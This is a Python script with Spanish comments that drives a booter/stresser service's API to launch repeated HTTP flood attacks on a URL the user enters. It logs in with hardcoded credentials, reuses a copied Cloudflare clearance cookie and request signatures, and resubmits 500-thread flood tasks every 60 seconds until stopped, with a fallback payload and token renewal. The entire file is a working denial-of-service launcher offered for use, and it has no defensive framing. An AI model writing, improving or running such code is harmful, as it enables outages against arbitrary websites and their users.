import requests
import json
import time
import signal
import sys
import random
import os

class StresserClient:
    def __init__(self):
        self.running = True
        self.access_token = None
        self.session = requests.Session()
        
        # Configurar encoding para la terminal
        if sys.platform.startswith('win'):
            os.system('chcp 65001 > nul')  # UTF-8 en Windows
        elif sys.platform.startswith('linux'):
            os.environ['PYTHONIOENCODING'] = 'utf-8'
        
        # User Agents rotativos
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15"
        ]
        
        # Configurar manejo de señales
        signal.signal(signal.SIGINT, self.signal_handler)

    def signal_handler(self, sig, frame):
        """Maneja Ctrl+C para detener el script gracefully"""
        print("\n[!] Deteniendo el script...")
        self.running = False
        sys.exit(0)

    def safe_input(self, prompt):
        """Input seguro con manejo de encoding"""
        try:
            return input(prompt).strip()
        except UnicodeDecodeError:
            print("[!] Error de encoding, intentando recuperar...")
            try:
                # Intentar con encoding alternativo
                import codecs
                return codecs.decode(input(prompt).strip().encode('latin-1'), 'utf-8')
            except:
                return ""

    def get_headers(self, endpoint_type="login"):
        """Genera headers dinámicos basados en el endpoint"""
        base_headers = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "User-Agent": random.choice(self.user_agents),
            "Origin": "https://stresser.rip",
            "Referer": "https://stresser.rip/dashboard",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin"
        }
        
        # Signature específica para cada endpoint
        signatures = {
            "login": "7128676f7e62656e2830287a65797e2826287f7866283028256b7f7e622566656d63642826287e63676f797e6b677a28303b3d3f333a3b3c383a3233383b77",
            "tasks": "7128676f7e62656e2830287a65797e2826287f7866283028257e6b7961792826287e63676f797e6b677a28303b3d3f33393d3e3c32333b393d77",
            "auth_me": "7128676f7e62656e2830286d6f7e2826287f7866283028256b7f7e6225676f2826287e63676f797e6b677a28303b3d3f33393d3e3839393f333877"
        }
        
        base_headers["x-signature"] = signatures.get(endpoint_type, signatures["login"])
        
        return base_headers

    def login(self):
        """Inicia sesión y obtiene token de acceso"""
        url = "https://stresser.rip/api/auth/login"
        
        data = {
            "username": "annay",
            "password": "annay32"
        }
        
        try:
            headers = self.get_headers("login")
            response = self.session.post(url, headers=headers, json=data, timeout=15)
            
            if response.status_code == 200:
                result = response.json()
                if result.get("success"):
                    print("[+] Login exitoso - Token obtenido")
                    return result["data"]["accessKey"]
            
            print(f"[-] Error en login ({response.status_code}): {response.text}")
            return None
            
        except Exception as e:
            print(f"[-] Error de conexion en login: {e}")
            return None

    def verify_session(self):
        """Verifica que la sesión sea válida"""
        if not self.access_token:
            return False
            
        url = "https://stresser.rip/api/auth/me"
        
        try:
            headers = self.get_headers("auth_me")
            headers["Authorization"] = f"Bearer {self.access_token}"
            
            response = self.session.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
                result = response.json()
                return result.get("success", False)
                
        except Exception as e:
            print(f"[-] Error verificando sesion: {e}")
            
        return False

    def create_task(self, target_url):
        """Crea una tarea de ataque"""
        if not self.access_token:
            print("[-] No hay token de acceso disponible")
            return False
            
        url = "https://stresser.rip/api/tasks"
        
        headers = self.get_headers("tasks")
        headers.update({
            "Authorization": f"Bearer {self.access_token}",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9,es;q=0.8",
            "Priority": "u=1, i",
            "Cookie": "cf_clearance=BmS8MG3W9j.LbGE_bSYA1GUmAXc1etteHxkqm12BnHw-1759365604-1.2.1.1-k9j4aqOmmSIkk3iAuCwyY3ct.iYT.pV5G28u1VPzbFvL2_oscG.YAeOYftQsI_1_WWOB832IjZ0JLJTI1OE_qniCRc70S3Pkbq_Qy5wQEStAhCaCQuxyZvKz0YMtg1lvmEAGFcKu3Bzzir8Q6AwNGVurqXV3.7edT_x022kWR1ShGcDR5X5VMRa5EPRrzRX8gzKpYOne.rIOZ4DsiW2cy_vsVRBO7wReuS1Fd_aGXN0"
        })
        
        # Payload principal
        data = {
            "duration": 60,
            "script": "FAST-HTTPS",
            "options": {
                "url": target_url,
                "browserEmulation": False,
                "threads": 500,
                "requests": 1000
            }
        }
        
        try:
            print(f"[->] Enviando ataque a: {target_url}")
            response = self.session.post(url, headers=headers, json=data, timeout=20)
            
            print(f"[i] Status Code: {response.status_code}")
            
            if response.status_code == 200:
                result = response.json()
                if result.get("success"):
                    task_id = result.get("data", {}).get("id", "N/A")
                    print(f"[+] Tarea creada exitosamente! ID: {task_id}")
                    return True
                else:
                    error_msg = result.get('error', 'Error desconocido')
                    print(f"[-] Error en API: {error_msg}")
                    return False
            elif response.status_code == 400:
                print(f"[-] Error 400 - Bad Request")
                print(f"[-] Respuesta: {response.text}")
                return self.create_task_alternative(target_url)
            else:
                print(f"[-] Error HTTP: {response.status_code}")
                print(f"[-] Respuesta: {response.text}")
                return False
                
        except Exception as e:
            print(f"[-] Error de conexion: {e}")
            return False

    def create_task_alternative(self, target_url):
        """Metodo alternativo si el principal falla"""
        url = "https://stresser.rip/api/tasks"
        
        headers = self.get_headers("tasks")
        headers.update({
            "Authorization": f"Bearer {self.access_token}",
            "Cookie": "cf_clearance=BmS8MG3W9j.LbGE_bSYA1GUmAXc1etteHxkqm12BnHw-1759365604-1.2.1.1-k9j4aqOmmSIkk3iAuCwyY3ct.iYT.pV5G28u1VPzbFvL2_oscG.YAeOYftQsI_1_WWOB832IjZ0JLJTI1OE_qniCRc70S3Pkbq_Qy5wQEStAhCaCQuxyZvKz0YMtg1lvmEAGFcKu3Bzzir8Q6AwNGVurqXV3.7edT_x022kWR1ShGcDR5X5VMRa5EPRrzRX8gzKpYOne.rIOZ4DsiW2cy_vsVRBO7wReuS1Fd_aGXN0"
        })
        
        # Payload alternativo
        data = {
            "duration": 120,
            "script": "FAST-HTTPS", 
            "target": target_url,
            "method": "HTTPS"
        }
        
        try:
            print("[->] Intentando con payload alternativo...")
            response = self.session.post(url, headers=headers, json=data, timeout=20)
            
            if response.status_code == 200:
                result = response.json()
                if result.get("success"):
                    print("[+] Tarea creada con metodo alternativo!")
                    return True
                    
            print(f"[-] Metodo alternativo fallo: {response.status_code}")
            return False
            
        except Exception as e:
            print(f"[-] Error en metodo alternativo: {e}")
            return False

    def main(self):
        """Funcion principal mejorada"""
        print("🚀 Stresser Client - Version Mejorada 2025")
        print("=" * 50)
        
        # Obtener target con input seguro
        try:
            target_url = self.safe_input("[?] Ingresa la URL objetivo: ")
        except Exception as e:
            print(f"[!] Error de input: {e}")
            print("[!] Usando URL por defecto...")
            target_url = "https://example.com"
        
        if not target_url:
            print("[-] URL no valida, usando por defecto")
            target_url = "https://example.com"
            
        # Formatear URL
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'https://' + target_url
        
        print(f"[🎯] Objetivo: {target_url}")
        print("-" * 50)
        
        # Login
        print("[?] Obteniendo token de acceso...")
        self.access_token = self.login()
        
        if not self.access_token:
            print("[-] No se pudo obtener acceso. Verifica credenciales.")
            return
        
        # Verificar sesion
        print("[?] Verificando sesion...")
        if not self.verify_session():
            print("[-] Sesion invalida")
            return
            
        print("[+] Sesion verificada correctamente")
        print("[->] Iniciando bucle de ataques...")
        print("[!] Presiona Ctrl+C para detener")
        print("-" * 50)
        
        cycle_count = 0
        consecutive_errors = 0
        
        while self.running:
            cycle_count += 1
            current_time = time.strftime("%Y-%m-%d %H:%M:%S")
            
            print(f"\n[🔄] Ciclo #{cycle_count} - {current_time}")
            
            # Crear tarea
            success = self.create_task(target_url)
            
            if success:
                print("[✅] Ataque enviado exitosamente")
                consecutive_errors = 0
            else:
                print("[❌] Error al enviar ataque")
                consecutive_errors += 1
                
                if consecutive_errors >= 2:
                    print("[🔄] Demasiados errores, renovando token...")
                    self.access_token = self.login()
                    consecutive_errors = 0
                    if not self.access_token:
                        print("[!] No se pudo renovar token, deteniendo...")
                        break
            
            # Espera entre ciclos
            wait_time = 60
            print(f"[⏳] Esperando {wait_time} segundos...")
            
            for i in range(wait_time):
                if not self.running:
                    break
                if i % 15 == 0 and i > 0:
                    print(f"    {i}/{wait_time}s...")
                time.sleep(1)
        
        print("\n[!] Script detenido")

# Ejecucion
if __name__ == "__main__":
    client = StresserClient()
    client.main()
